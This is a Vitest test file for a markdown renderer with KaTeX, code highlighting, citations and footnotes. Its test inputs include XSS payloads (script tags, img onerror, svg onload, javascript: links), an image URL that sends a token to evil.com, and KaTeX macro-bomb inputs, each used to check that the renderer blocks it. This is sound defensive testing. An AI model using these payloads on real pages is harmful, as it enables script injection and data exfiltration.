import { describe, expect, it } from 'vitest'

import { escapeHtml, renderMarkdown, stripDuplicateHeading } from '@/utils/markdown'

describe('markdown renderer', () => {
  it('escapes raw HTML before formatting', () => {
    const html = renderMarkdown('<script>alert(1)</script> **safe**')
    expect(html).not.toContain('<script>')
    expect(html).toContain('&lt;script&gt;alert(1)&lt;/script&gt;')
    expect(html).toContain('<strong>safe</strong>')
    expect(escapeHtml('a > b & "c"')).toBe('a &gt; b &amp; &quot;c&quot;')
  })

  it('blocks common XSS vectors including event handlers, iframe, img onerror and svg', () => {
    const html = renderMarkdown(
      '<img src=x onerror="alert(1)"> <svg onload=alert(1)> <iframe src="https://evil.test"></iframe>',
    )
    expect(html).not.toContain('<img')
    expect(html).not.toContain('<svg')
    expect(html).not.toContain('<iframe')
    expect(html).toContain('&lt;img')
  })

  it('renders single and grouped blockquotes cleanly', () => {
    const html = renderMarkdown('> 第一行引用\n> 第二行引用\n\n普通段落')
    expect(html).toContain('<blockquote>')
    expect(html).toContain('第一行引用')
    expect(html).toContain('<br>')
    expect(html).toContain('第二行引用')
    expect(html).toContain('<p>普通段落</p>')
  })

  it('renders horizontal rules, bold, italic, and preserves inline code spans', () => {
    const html = renderMarkdown('重点 *斜体* 与 **加粗** 和 `a * b * c`\n\n---')
    expect(html).toContain('<em>斜体</em>')
    expect(html).toContain('<strong>加粗</strong>')
    expect(html).toContain('<code>a * b * c</code>')
    expect(html).toContain('<hr>')
  })

  it('renders fenced code blocks with language tag, syntax highlighting and copy button', () => {
    const html = renderMarkdown('```python\ndef hello(x):\n    return x + 1\n```')
    expect(html).toContain('<div class="md-code-block">')
    expect(html).toContain('<span class="md-code-lang">python</span>')
    expect(html).toContain('data-copy-code')
    expect(html).toContain('class="hljs language-python"')
    expect(html).toContain('hljs-keyword')
  })

  it('highlights typescript/json/bash and falls back to plain code when fence has no language', () => {
    const tsHtml = renderMarkdown('```ts\nconst n: number = 42\n```')
    expect(tsHtml).toContain('class="hljs language-ts"')
    expect(tsHtml).toContain('hljs-number')

    const plainHtml = renderMarkdown('```\nplain text\n```')
    expect(plainHtml).toContain('<span class="md-code-lang">code</span>')
    expect(plainHtml).toContain('plain text')
  })

  it('renders pipe tables with inline formatting, escaped pipes and <br> line breaks', () => {
    const html = renderMarkdown('| 列 | 值 |\n| --- | --- |\n| **A** \\| 组 | `1`<br>第二行 |')
    expect(html).toContain('<table class="md-table">')
    expect(html).toContain('<strong>A</strong> | 组')
    expect(html).toMatch(/<code>1<\/code><br\s*\/?>\s*第二行/)
  })

  it('renders nested unordered and ordered lists', () => {
    const html = renderMarkdown('- 外层一\n  1. 内层一\n  2. 内层二\n- 外层二')
    expect(html).toContain('<ul>')
    expect(html).toContain('<ol>')
    expect(html).toContain('外层一')
    expect(html).toContain('内层一')
  })

  it('renders read-only task list checkboxes', () => {
    const html = renderMarkdown('- [x] 已完成事项\n- [ ] 待办事项')
    expect(html).toContain('class="md-task-list"')
    expect(html).toContain('class="md-task-item"')
    expect(html).toContain('type="checkbox" class="md-task-checkbox" disabled checked')
    expect(html).toContain('type="checkbox" class="md-task-checkbox" disabled aria-label="未完成"')
  })

  it('renders footnotes with internal anchor links allowed by validateLink', () => {
    const html = renderMarkdown('正文带脚注[^1]。\n\n[^1]: 这是脚注说明。')
    expect(html).toContain('href="#fn1"')
    expect(html).toContain('id="fnref1"')
    expect(html).toContain('class="footnotes"')
    expect(html).toContain('这是脚注说明。')
  })

  it('renders inline and display KaTeX math formulas', () => {
    const inlineHtml = renderMarkdown('质能方程 $E = mc^2$ 成立。')
    expect(inlineHtml).toContain('class="md-math-inline"')
    expect(inlineHtml).toContain('class="katex"')

    const blockHtml = renderMarkdown('$$\n\\sum_{i=1}^{n} x_i = S\n$$')
    expect(blockHtml).toContain('class="md-math-block"')
    expect(blockHtml).toContain('katex-display')
  })

  it('renders single-line display KaTeX math and falls back gracefully on invalid LaTeX', () => {
    const single = renderMarkdown('$$a^2 + b^2 = c^2$$')
    expect(single).toContain('class="md-math-block"')
    expect(single).toContain('katex-display')

    const broken = renderMarkdown('$$\\invalidcommand{$$')
    expect(broken).toContain('class="md-math-block"')
    expect(broken).toContain('invalidcommand')
  })

  it('does not misparse currency amounts like $100 or $50 - $80 as KaTeX math', () => {
    const price = renderMarkdown('单价 $100，活动价 $50 - $80，区间 $12.50–$20.00。')
    expect(price).not.toContain('class="katex"')
    expect(price).not.toContain('md-math-inline')
    expect(price).toContain('$100')
    expect(price).toContain('$50 - $80')
  })

  it('strips duplicate leading H1 matching artifact title while preserving distinct headings', () => {
    expect(stripDuplicateHeading('# 总结报告\n\n正文内容', '总结报告')).toBe('正文内容')
    expect(stripDuplicateHeading('# 其他标题\n\n正文内容', '总结报告')).toBe('# 其他标题\n\n正文内容')
  })

  it('renders matched inline citations alongside math, links, and leaves inline code raw', () => {
    const html = renderMarkdown(
      '根据 $E=mc^2$ 与 [文档](https://example.com/a) 结论成立 [S1]，详见 [report.pdf p.3]，但 `[S1]` 和 `$[S1]$` 代码/公式内不转换。',
      [
        {
          file_id: 'f1',
          filename: 'report.pdf',
          page_no: 3,
          source_id: 'S1',
          chunk_id: 'c1',
          heading_path: '第二章 > 核心结论',
        },
      ],
    )
    expect(html).toContain('class="md-cite" data-cite-idx="0"')
    expect(html).toContain('>[S1]</button>')
    expect(html).toContain('>[report.pdf p.3]</button>')
    expect(html).toContain('<code>[S1]</code>')
    expect(html).toContain('class="katex"')
    expect(html).toContain('href="https://example.com/a"')
  })

  it('renders safe http/https links including balanced parentheses and escapes query ampersands', () => {
    const html = renderMarkdown(
      '参考 [官方文档](https://example.com/docs?a=1&b=2)、[维基](https://en.wikipedia.org/wiki/Foo_(bar)) 与 [本地](http://localhost:8000/ok)',
    )
    expect(html).toContain(
      '<a href="https://example.com/docs?a=1&amp;b=2" target="_blank" rel="noopener noreferrer" class="md-link">官方文档</a>',
    )
    expect(html).toContain(
      '<a href="https://en.wikipedia.org/wiki/Foo_(bar)" target="_blank" rel="noopener noreferrer" class="md-link">维基</a>',
    )
    expect(html).toContain(
      '<a href="http://localhost:8000/ok" target="_blank" rel="noopener noreferrer" class="md-link">本地</a>',
    )
  })

  it('keeps links inside inline code raw and blocks dangerous or relative schemes', () => {
    const html = renderMarkdown(
      '代码 `[x](https://example.com)` 坏链 [a](javascript:alert(1)) [b](data:text/html,hi) [c](vbscript:msg) [d](/relative/path)',
    )
    expect(html).toContain('<code>[x](https://example.com)</code>')
    expect(html).not.toContain('href="javascript:')
    expect(html).not.toContain('href="data:')
    expect(html).not.toContain('href="vbscript:')
    expect(html).not.toContain('href="/relative/path"')
    expect(html).not.toContain('<a ')
  })

  it('falls back to escaped plain code for unknown fence languages', () => {
    const html = renderMarkdown('```unknownlang\n<tag> & value\n```')
    expect(html).toContain('<span class="md-code-lang">unknownlang</span>')
    expect(html).toContain('&lt;tag&gt; &amp; value')
    expect(html).not.toContain('language-unknownlang')
  })

  it('renders multiple distinct citations in a single sentence cleanly', () => {
    const html = renderMarkdown('综合 [S1] 与 [S2] 可得最终结论。', [
      { file_id: 'f1', filename: 'a.pdf', page_no: 1, source_id: 'S1' },
      { file_id: 'f2', filename: 'b.pdf', page_no: 4, source_id: 'S2' },
    ])
    expect(html).toContain('data-cite-idx="0"')
    expect(html).toContain('data-cite-idx="1"')
    expect(html).toContain('>[S1]</button>')
    expect(html).toContain('>[S2]</button>')
  })

  it('supports inline KaTeX formulas inside aligned Markdown table cells', () => {
    const html = renderMarkdown('| 指标 | 公式 |\n| :--- | ---: |\n| 能量 | $x^2 + y^2$ |')
    expect(html).toContain('<table class="md-table">')
    expect(html).toContain('class="md-math-inline"')
    expect(html).toContain('class="katex"')
  })

  it('keeps standalone currency $50 plain while rendering $x+y$ math in the same sentence', () => {
    const html = renderMarkdown('预算 $50，按公式 $x+y$ 计算。')
    expect(html).toContain('$50')
    expect(html).toContain('class="md-math-inline"')
    expect(html).toContain('class="katex"')
  })

  it('handles empty and whitespace-only markdown safely', () => {
    expect(renderMarkdown('')).toBe('')
    expect(renderMarkdown('   \n\t  ')).toBe('')
  })

  it('blocks external Markdown images to prevent data exfiltration', () => {
    const html = renderMarkdown(
      '正文 ![敏感图](https://evil.com/steal?token=secret) 以及 ![](https://tracker.test/p.gif)',
    )
    expect(html).not.toContain('<img')
    expect(html).not.toContain('evil.com')
    expect(html).not.toContain('tracker.test')
    expect(html).toContain('md-img-blocked')
    expect(html).toContain('[图片：敏感图]')
    expect(html).toContain('[图片]')
  })

  it('scopes footnote anchor IDs per docId so multiple messages do not collide', () => {
    const src = '说明[^1]。\n\n[^1]: 注释内容。'
    const htmlA = renderMarkdown(src, { docId: 'msg-1' })
    const htmlB = renderMarkdown(src, { docId: 'msg-2' })
    expect(htmlA).toContain('href="#fn-msg-1-1"')
    expect(htmlA).toContain('id="fnref-msg-1-1"')
    expect(htmlA).toContain('id="fn-msg-1-1"')
    expect(htmlB).toContain('href="#fn-msg-2-1"')
    expect(htmlB).toContain('id="fnref-msg-2-1"')
    expect(htmlB).toContain('id="fn-msg-2-1"')
    expect(htmlA).not.toContain('#fn-msg-2-1')
  })

  it('enforces KaTeX maxSize and maxExpand limits against layout/macro DoS', () => {
    // Macro expansion bomb must not hang or throw; throwOnError: false renders error span safely.
    const macroBomb = renderMarkdown('$\\def\\a{\\a}\\a$')
    expect(macroBomb).toContain('md-math-inline')
    expect(macroBomb).toContain('katex-error')

    // Oversized rule gets clamped by maxSize: 20 (HTML styles emit 20em, never 999em).
    const hugeRule = renderMarkdown('$\\rule{999em}{999em}$')
    expect(hugeRule).toContain('md-math-inline')
    expect(hugeRule).toContain('border-right-width:20em')
    expect(hugeRule).toContain('width="20em"')
    expect(hugeRule).not.toContain('border-right-width:999em')
  })
})
